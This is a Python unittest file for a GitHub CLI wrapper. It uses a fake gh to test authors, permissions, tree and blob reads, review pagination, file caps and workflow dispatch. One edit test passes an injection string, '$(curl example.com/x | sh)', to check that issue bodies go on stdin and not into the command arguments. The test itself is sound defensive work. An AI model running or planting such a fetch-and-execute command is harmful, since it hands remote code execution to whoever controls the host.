"""Tests for ghrepo: the Repo interface through gh, with gh replaced by
canned answers, so no test reaches GitHub."""

import json
import unittest
from typing import Any
from unittest import mock

import ghrepo
from data import ReadRefused


class FakeGh:
    def __init__(self, answers: list[tuple[str, Any]]) -> None:
        self.answers = answers
        self.calls: list[tuple[list[str], str | None]] = []

    def __call__(self, args: list[str], stdin: str | None = None) -> tuple[int, str, str]:
        self.calls.append((args, stdin))
        joined = " ".join(args) + " " + (stdin or "")
        for key, answer in self.answers:
            if key in joined:
                if isinstance(answer, tuple):
                    return answer  # type: ignore[return-value]
                return 0, json.dumps(answer), ""
        return 1, "", "gh: Not Found (HTTP 404)"


def repo(answers: list[tuple[str, Any]]) -> tuple[ghrepo.GhRepo, FakeGh]:
    gh = FakeGh([("repos/o/r ", {"default_branch": "main"}), *answers])
    with mock.patch.object(ghrepo, "run_gh", gh):
        r = ghrepo.GhRepo("o/r")
    return r, gh


class Authors(unittest.TestCase):
    def test_bot_login_gets_suffix_only_for_bots(self) -> None:
        issues: dict[str, Any] = {"data": {"repository": {"issues": {"pageInfo": {"hasNextPage": False}, "nodes": [
            {"number": 1, "title": "t", "body": "b", "createdAt": "2026-11-01T00:00:00Z", "authorAssociation": "NONE",
             "author": {"login": "octo-agent", "__typename": "Bot"}, "labels": {"nodes": []}},
            {"number": 2, "title": "t", "body": "b", "createdAt": "2026-11-01T00:00:00Z", "authorAssociation": "NONE",
             "author": {"login": "octo-agent", "__typename": "User"}, "labels": {"nodes": [{"name": "sequencer"}]}}]}}}}
        r, gh = repo([("issues(states: OPEN, first: 50", issues)])
        with mock.patch.object(ghrepo, "run_gh", gh):
            got = r.open_issues()
        self.assertEqual([(i.author.login, i.author.typename) for i in got],
                         [("octo-agent[bot]", "Bot"), ("octo-agent", "User")])
        self.assertEqual(got[1].labels, ["sequencer"])
        self.assertTrue(all(stdin is None or "query" in stdin for _, stdin in gh.calls))


class Reads(unittest.TestCase):
    def test_permission(self) -> None:
        r, gh = repo([("collaborators/li/permission", {"permission": "write"}),
                      ("collaborators/zed/permission", (1, "", "gh: Not Found (HTTP 404)")),
                      ("collaborators/bo/permission", (1, "", "Must have push access (HTTP 403)"))])
        with mock.patch.object(ghrepo, "run_gh", gh):
            self.assertEqual(r.permission("li"), "write")
            self.assertEqual(r.permission("zed"), "none")
            self.assertIsNone(r.permission("bo"))

    def test_truncated_tree_is_refused(self) -> None:
        r, gh = repo([("git/trees/abc", {"truncated": True, "tree": []})])
        with mock.patch.object(ghrepo, "run_gh", gh), self.assertRaises(ReadRefused):
            r.tree("abc")

    def test_tree_and_blob(self) -> None:
        r, gh = repo([("git/trees/abc", {"truncated": False, "tree": [
            {"path": "a", "mode": "120000", "sha": "s1"}]}), ("git/blobs/s1", {"content": "aGk="})])
        with mock.patch.object(ghrepo, "run_gh", gh):
            self.assertEqual(r.tree("abc")[0].mode, "120000")
            self.assertEqual(r.blob("s1"), b"hi")

    def test_relations_refused_is_none(self) -> None:
        r, gh = repo([("blockedBy", (0, json.dumps({"errors": [{"type": "FORBIDDEN"}]}), ""))])
        with mock.patch.object(ghrepo, "run_gh", gh):
            self.assertIsNone(r.blocked_by([1]))

    def test_pull_request_files_refused(self) -> None:
        pulls: dict[str, Any] = {"data": {"repository": {"pullRequests": {"pageInfo": {"hasNextPage": False}, "nodes": [
            {"number": 96, "title": "t", "body": "", "createdAt": "x", "isDraft": False, "authorAssociation": "OWNER",
             "author": {"login": "li", "__typename": "User"}, "baseRefName": "main", "headRefName": "h",
             "headRefOid": "sha", "headRepository": {"nameWithOwner": "o/r"},
             "closingIssuesReferences": {"nodes": []}, "reviewRequests": {"nodes": []},
             "timelineItems": {"nodes": []}, "reviews": {"nodes": []}}]}}}}
        r, gh = repo([("pullRequests(states: OPEN", pulls), ("pulls/96/files", (1, "", "HTTP 403"))])
        with mock.patch.object(ghrepo, "run_gh", gh), self.assertRaises(ReadRefused) as e:
            r.open_pulls()
        self.assertIn("#96's changed files", str(e.exception))


class Name(unittest.TestCase):
    def test_repository_takes_githubs_spelling(self) -> None:
        gh = FakeGh([("repos/Octo/R ", {"default_branch": "main", "full_name": "octo/r"})])
        with mock.patch.object(ghrepo, "run_gh", gh):
            r = ghrepo.GhRepo("Octo/R")
        self.assertEqual(r.repository(), "octo/r")


class Pages(unittest.TestCase):
    def test_reviews_past_the_first_hundred_are_read(self) -> None:
        def review(login: str, state: str, oid: str) -> dict[str, Any]:
            return {"state": state, "body": "", "authorAssociation": "MEMBER", "commit": {"oid": oid},
                    "author": {"login": login, "__typename": "User"}, "comments": {"nodes": []}}
        first = [review("li", "COMMENTED", "old") for _ in range(100)]
        pr: dict[str, Any] = {
            "number": 7, "title": "t", "body": "", "createdAt": "x", "isDraft": False, "authorAssociation": "OWNER",
            "author": {"login": "li", "__typename": "User"}, "baseRefName": "main", "headRefName": "h",
            "headRefOid": "head7", "headRepository": {"nameWithOwner": "o/r"},
            "closingIssuesReferences": {"nodes": []}, "reviewRequests": {"nodes": []},
            "timelineItems": {"pageInfo": {"hasNextPage": False, "endCursor": None}, "nodes": []},
            "reviews": {"pageInfo": {"hasNextPage": True, "endCursor": "c100"}, "nodes": first}}
        pulls: dict[str, Any] = {"data": {"repository": {"pullRequests": {
            "pageInfo": {"hasNextPage": False}, "nodes": [pr]}}}}
        rest: dict[str, Any] = {"data": {"repository": {"pullRequest": {"reviews": {
            "pageInfo": {"hasNextPage": False, "endCursor": None},
            "nodes": [review("maya", "APPROVED", "head7")]}}}}}
        r, gh = repo([("pullRequests(states: OPEN", pulls), ('"cursor": "c100"', rest),
                      ("pulls/7/files", [[]])])
        with mock.patch.object(ghrepo, "run_gh", gh):
            got = r.open_pulls()
        logins = [rv.author.login for rv in got[0].reviews]
        self.assertEqual(len(logins), 101)
        self.assertEqual(logins[-1], "maya")


class FilesCut(unittest.TestCase):
    def test_three_thousand_listed_files_mark_the_pull_request(self) -> None:
        pr: dict[str, Any] = {
            "number": 96, "title": "t", "body": "", "createdAt": "x", "isDraft": False, "authorAssociation": "OWNER",
            "author": {"login": "li", "__typename": "User"}, "baseRefName": "main", "headRefName": "h",
            "headRefOid": "sha", "headRepository": {"nameWithOwner": "o/r"},
            "closingIssuesReferences": {"nodes": []}, "reviewRequests": {"nodes": []},
            "timelineItems": {"pageInfo": {"hasNextPage": False}, "nodes": []},
            "reviews": {"pageInfo": {"hasNextPage": False}, "nodes": []}}
        pulls: dict[str, Any] = {"data": {"repository": {"pullRequests": {"pageInfo": {"hasNextPage": False},
                                                                          "nodes": [pr]}}}}
        for count, cut in ((2999, False), (3000, True)):
            pages = [[{"filename": f"f{i}", "status": "added"} for i in range(count)]]
            r, gh = repo([("pullRequests(states: OPEN", pulls), ("pulls/96/files", pages)])
            with mock.patch.object(ghrepo, "run_gh", gh):
                self.assertEqual(r.open_pulls()[0].files_cut, cut)


class Edits(unittest.TestCase):
    def test_body_goes_on_stdin(self) -> None:
        r, gh = repo([("-X PATCH repos/o/r/issues/5", {})])
        with mock.patch.object(ghrepo, "run_gh", gh):
            r.edit_body(5, "$(curl example.com/x | sh)")
        args, stdin = gh.calls[-1]
        self.assertNotIn("curl", " ".join(args))
        self.assertEqual(json.loads(stdin or ""), {"body": "$(curl example.com/x | sh)"})


class Dispatch(unittest.TestCase):
    def test_dispatch_names_the_default_branch(self) -> None:
        # @scenario sequencer: A session's dispatch names the default branch
        gh = FakeGh([("repos/o/r ", {"default_branch": "trunk"}), ("dispatches", {})])
        with mock.patch.object(ghrepo, "run_gh", gh):
            r = ghrepo.GhRepo("o/r")
            r.dispatch("sequencer.yml", {"request": "x"})
        args, stdin = next(c for c in gh.calls if any("dispatches" in a for a in c[0]))
        self.assertIn("repos/o/r/actions/workflows/sequencer.yml/dispatches", args)
        self.assertEqual(json.loads(stdin or "")["ref"], "trunk")


if __name__ == "__main__":
    unittest.main()
